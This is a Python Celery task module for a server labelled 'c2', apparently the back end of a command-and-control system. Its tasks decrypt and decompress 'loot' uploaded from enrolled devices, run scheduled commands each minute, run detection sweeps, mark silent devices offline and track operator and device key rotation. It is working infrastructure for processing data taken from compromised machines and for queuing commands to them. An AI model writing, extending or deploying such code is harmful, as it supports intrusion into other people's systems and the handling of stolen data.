from celery import Celery
from config import Config

celery_app = Celery(
    "c2",
    broker=Config.CELERY_BROKER_URL,
    backend=Config.CELERY_RESULT_BACKEND,
)

celery_app.conf.update(
    task_serializer="json",
    result_serializer="json",
    accept_content=["json"],
    timezone="UTC",
    enable_utc=True,
    task_acks_late=True,
    worker_prefetch_multiplier=1,
    task_time_limit=120,
    task_soft_time_limit=90,
    result_expires=Config.DECRYPT_CACHE_TTL,
)

celery_app.conf.beat_schedule = {
    "execute-scheduled-commands": {
        "task": "c2.execute_scheduled_commands",
        "schedule": 60.0,
    },
    "detection-sweep": {
        "task": "c2.detection_sweep",
        "schedule": 300.0,
    },
}


@celery_app.task(bind=True, name="c2.decrypt_loot")
def decrypt_loot_task(self, loot_id: int):
    from app import app
    from extensions import db
    from models import Loot, Device, DeviceDEKHistory
    from crypto_layer import decrypt_loot_raw, unwrap_dek
    import hashlib
    import base64

    try:
        import zstandard as zstd
    except ImportError:
        zstd = None

    with app.app_context():
        row = db.session.get(Loot, loot_id)
        if row is None:
            return {"err": "not_found"}
        device = db.session.get(Device, row.device_id)
        if device is None:
            return {"err": "device_missing"}

        dek = None
        if row.dek_epoch == device.dek_epoch and device.wrapped_dek is not None:
            dek = unwrap_dek(device.wrapped_dek, device.id, device.dek_epoch)
        else:
            hist = DeviceDEKHistory.query.filter_by(
                device_id=device.id, epoch=row.dek_epoch).first()
            if hist is None:
                return {"err": "dek_unavailable", "epoch": row.dek_epoch}
            dek = unwrap_dek(hist.wrapped_dek, device.id, hist.epoch)

        raw = decrypt_loot_raw(dek, row.device_id, row.ciphertext)
        if raw is None:
            return {"err": "decrypt_failed"}

        if row.compressed:
            if zstd is None:
                return {"err": "zstandard_not_installed"}
            try:
                raw = zstd.ZstdDecompressor().decompress(base64.b64decode(raw))
            except Exception:
                return {"err": "decompress_failed"}

        try:
            plaintext = raw.decode("utf-8", errors="replace")
        except Exception:
            plaintext = base64.b64encode(raw).decode()

        integrity_ok = hashlib.sha256(raw).hexdigest() == row.content_sha256
        return {
            "loot_id": loot_id,
            "content": plaintext if integrity_ok else None,
            "integrity_ok": integrity_ok,
        }


@celery_app.task(bind=True, name="c2.cleanup_orphans")
def cleanup_orphans_task(self):
    from app import app
    from extensions import db
    from models import ChunkSession
    from datetime import datetime
    from config import Config
    import os

    with app.app_context():
        now = datetime.utcnow()
        expired = ChunkSession.query.filter(
            ChunkSession.status == "open",
            ChunkSession.expires_at < now,
        ).all()
        removed = 0
        for cs in expired:
            if cs.buffer_path and os.path.exists(cs.buffer_path):
                try:
                    os.unlink(cs.buffer_path)
                    removed += 1
                except OSError:
                    pass
            cs.status = "aborted"
        db.session.commit()

        total = 0
        all_open = ChunkSession.query.filter_by(status="open").all()
        for cs in all_open:
            if cs.buffer_path and os.path.exists(cs.buffer_path):
                total += os.path.getsize(cs.buffer_path)
        if total > Config.CHUNK_MAX_TOTAL_BYTES:
            all_open.sort(key=lambda c: c.created_at)
            for cs in all_open:
                if total <= Config.CHUNK_MAX_TOTAL_BYTES:
                    break
                if cs.buffer_path and os.path.exists(cs.buffer_path):
                    sz = os.path.getsize(cs.buffer_path)
                    try:
                        os.unlink(cs.buffer_path)
                        total -= sz
                        removed += 1
                    except Exception:
                        pass
                cs.status = "aborted"
            db.session.commit()

        return {"expired": len(expired), "removed_files": removed}


@celery_app.task(bind=True, name="c2.audit_anchor")
def audit_anchor_task(self):
    from app import app
    from merkle_audit import anchor_root
    with app.app_context():
        return anchor_root()


@celery_app.task(bind=True, name="c2.device_health_sweep")
def device_health_sweep_task(self):
    from app import app
    from extensions import db
    from models import Device
    from datetime import datetime, timedelta
    from config import Config
    with app.app_context():
        cutoff = datetime.utcnow() - timedelta(
            seconds=Config.DELIVERY_TIMEOUT_SECONDS * 3)
        updated = Device.query.filter(
            Device.status == "active",
            Device.last_seen < cutoff,
        ).update({"status": "offline"})
        db.session.commit()
        return {"marked_offline": updated}


@celery_app.task(bind=True, name="c2.key_rotation_check")
def key_rotation_check_task(self):
    from app import app
    from extensions import db
    from models import Device, Operator
    from datetime import datetime, timedelta
    from config import Config
    with app.app_context():
        cutoff = datetime.utcnow() - timedelta(days=Config.PSK_MAX_AGE_DAYS)
        stale_devices = Device.query.filter(
            Device.psk_rotated_at < cutoff,
            Device.status == "active",
        ).count()
        stale_ops = Operator.query.filter(
            Operator.key_rotated_at < cutoff,
            Operator.active == True,
        ).count()
        return {"stale_devices": stale_devices, "stale_operators": stale_ops}
